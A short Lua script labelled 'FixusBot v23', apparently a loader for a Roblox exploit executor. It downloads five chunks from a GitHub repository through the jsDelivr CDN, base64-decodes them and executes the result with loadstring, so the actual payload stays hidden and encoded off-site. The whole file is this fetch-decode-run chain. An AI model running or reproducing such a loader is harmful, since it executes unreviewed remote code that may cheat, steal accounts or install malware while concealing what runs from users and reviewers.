-- FixusBot v23
local u="https://cdn.jsdelivr.net/gh/marcelobatizado-commits/VoidSky@main/"
local t={}
for i=0,4 do
	local x=game:HttpGet(u.."fb23b"..i..".txt")
	assert(x and #x>20,"falha b"..i)
	t[#t+1]=x
end
local b='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/'
local function dec(data)
	data=string.gsub(data,'[^'..b..'=]','')
	return (data:gsub('.',function(x)
		if x=='=' then return '' end
		local r,f='',(b:find(x)-1)
		for i=6,1,-1 do r=r..(f%2^i-f%2^(i-1)>0 and '1' or '0') end
		return r
	end):gsub('%d%d%d?%d?%d?%d?%d?%d?',function(x)
		if #x~=8 then return '' end
		local c=0
		for i=1,8 do c=c+(x:sub(i,i)=='1' and 2^(8-i) or 0) end
		return string.char(c)
	end))
end
local src=dec(table.concat(t))
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
